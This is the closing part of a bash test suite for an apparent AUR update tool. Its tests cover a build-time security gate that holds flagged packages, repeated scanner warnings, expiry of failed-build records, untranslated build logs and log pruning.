    aur_helper_rebuild() { echo "dangerous pattern" > "$AUR_GATE_DIR/held/ul-pkg"; return 1; }
    # shellcheck disable=SC2329
    aur_makepkg_build() { return 1; }

    aur_upgrade_one "$state/paru" ul-pkg >/dev/null 2>&1 || rc=$?
    [[ $rc -eq 2 ]] || exit 1
    [[ "$AUR_LAST_REASON" == "DANGER at build time: dangerous pattern" ]] || exit 1
    [[ ! -e "$AUR_GATE_DIR/held/ul-pkg" ]] || exit 1

    AUR_GATE_DIR=""
    source "$PROJECT_DIR/lib/aurbuild.sh"
    source "$PROJECT_DIR/lib/aur.sh"
}

# Test 19: warnings already seen are summarised, new ones spelled out
#
# The review reads the whole PKGBUILD, so a package keeps raising the same
# warnings on every release. A preview never counts as having seen them.
test_scan_warnings_seen() {
    local state out
    state=$(mktemp -d)
    trap 'rm -rf "$state"' RETURN
    use_test_git

    write_content_scan_stub "$state"
    make_test_repo "$state/repos/ul-warn" ul-warn "# WARN"
    aur_fetch_repo() { [[ -d "$state/repos/$1/.git" ]]; }
    aur_repo_dir() { echo "$state/repos/$1"; }
    AUR_SCAN_BIN="$state/cachyos-pi-scan"
    ENABLE_AUR_SCAN=true
    export XDG_CACHE_HOME="$state/cache"
    export LOG_DIR="$state/logs"

    out=$(aur_classify_pending "ul-warn 1-1 -> 2-1" preview)
    [[ "$out" == *"1 warning: Touches a home directory"* ]] || exit 1
    out=$(aur_classify_pending "ul-warn 1-1 -> 2-1" run)
    [[ "$out" == *"1 warning: Touches a home directory"* ]] || exit 1
    out=$(aur_classify_pending "ul-warn 1-1 -> 2-1" run)
    [[ "$out" == *"1 warning, unchanged since the last review"* ]] || exit 1
    out=$(aur_classify_pending "ul-warn 1-1 -> 2-1" preview)
    [[ "$out" == *"unchanged since the last review"* ]] || exit 1

    # Once clean, a later warning is new again
    sed -i '/WARN/d' "$state/repos/ul-warn/PKGBUILD"
    aur_classify_pending "ul-warn 1-1 -> 2-1" run >/dev/null
    echo "# WARN" >> "$state/repos/ul-warn/PKGBUILD"
    out=$(aur_classify_pending "ul-warn 1-1 -> 2-1" run)
    [[ "$out" == *"1 warning: Touches a home directory"* ]] || exit 1

    AUR_SCAN_BIN="cachyos-pi-scan"
    ENABLE_AUR_SCAN=false
    source "$PROJECT_DIR/lib/aurbuild.sh"
    source "$PROJECT_DIR/lib/aurscan.sh"
}

# Test 20: any failed build is retried after a week
#
# paru reports a devel package's pending version as "latest-commit" whatever
# the commit, so that record can never be outdated by a new version. The others
# can fail for a reason that goes away without one, such as a dependency fixed
# in the repositories.
test_failure_memory_expires() {
    local state file
    state=$(mktemp -d)
    trap 'rm -rf "$state"' RETURN
    export XDG_CACHE_HOME="$state/cache"
    file="$(aur_failure_file)"

    aur_record_failure ul-thing-git latest-commit "build failed"
    aur_record_failure ul-thing 2.0-1 "build failed"
    aur_failure_reason ul-thing-git latest-commit >/dev/null || exit 1
    aur_failure_reason ul-thing 2.0-1 >/dev/null || exit 1

    # Recorded eight days ago
    sed -i "s/\t$(date +%Y-%m-%d)$/\t$(date -d '-8 days' +%Y-%m-%d)/" "$file"
    aur_failure_reason ul-thing-git latest-commit >/dev/null && exit 1
    aur_failure_reason ul-thing 2.0-1 >/dev/null && exit 1
    return 0
}

# Test 21: build output is read untranslated, the rest of the locale is kept
test_untranslated() {
    local out
    out=$(LC_ALL=es_ES.UTF-8 LANGUAGE=es aur_untranslated env)
    grep -qx "LC_MESSAGES=C" <<< "$out" || exit 1
    grep -qx "LANG=es_ES.UTF-8" <<< "$out" || exit 1
    grep -qx "LC_ALL=" <<< "$out" || exit 1
    grep -qx "LANGUAGE=" <<< "$out" || exit 1

    # Every build step runs that way, so its log is in English
    local log
    log=$(mktemp)
    LANG=es_ES.UTF-8 aur_run_step "env" "$log" env >/dev/null
    grep -qx "LC_MESSAGES=C" "$log" || { rm -f "$log"; exit 1; }
    rm -f "$log"

    # With a translated compiler at hand, its messages come out in English,
    # the wording the escalation's patterns match
    if command -v gcc &>/dev/null && grep -qix 'es_ES.utf8' <<< "$(locale -a 2>/dev/null)" \
        && [[ -f /usr/share/locale/es/LC_MESSAGES/gcc.mo ]]; then
        out=$(LANG=es_ES.UTF-8 aur_untranslated gcc -x c -o /dev/null - <<< 'int main(void) { return x; }' 2>&1 || true)
        [[ "$out" == *"undeclared"* ]] || exit 1
    fi
}

# Test 22: old build logs and review reports are removed
test_prune_logs() {
    local state
    state=$(mktemp -d)
    trap 'rm -rf "$state"' RETURN
    export LOG_DIR="$state/logs"

    mkdir -p "$LOG_DIR/build" "$LOG_DIR/scan"
    touch -d '40 days ago' "$LOG_DIR/build/old.log" "$LOG_DIR/scan/old.json"
    touch "$LOG_DIR/build/new.log" "$LOG_DIR/scan/new.json" "$LOG_DIR/updatelite.log"
    touch -d '40 days ago' "$LOG_DIR/updatelite.log"

    aur_prune_logs
    [[ ! -e "$LOG_DIR/build/old.log" && ! -e "$LOG_DIR/scan/old.json" ]] || exit 1
    [[ -e "$LOG_DIR/build/new.log" && -e "$LOG_DIR/scan/new.json" ]] || exit 1
    # Only the AUR logs are pruned
    [[ -e "$LOG_DIR/updatelite.log" ]] || exit 1
}

# Run tests
test_function_exists
test_module_disable
test_helper_detection
test_paru_list_pending
test_paru_retry_scope
test_paru_holds_and_ignore
test_paru_retry_failed
test_scan_findings_parse
test_scan_verdicts
test_scan_unavailable
test_aur_failure_memory
test_aur_pkgbase
test_aur_makepkg_repo_check
test_aur_install_built_split
test_aur_error_tail_progress
test_scan_gate
test_scan_gate_split
test_gate_check
test_upgrade_one_gate_held
test_scan_warnings_seen
test_failure_memory_expires
test_untranslated
test_prune_logs

exit 0
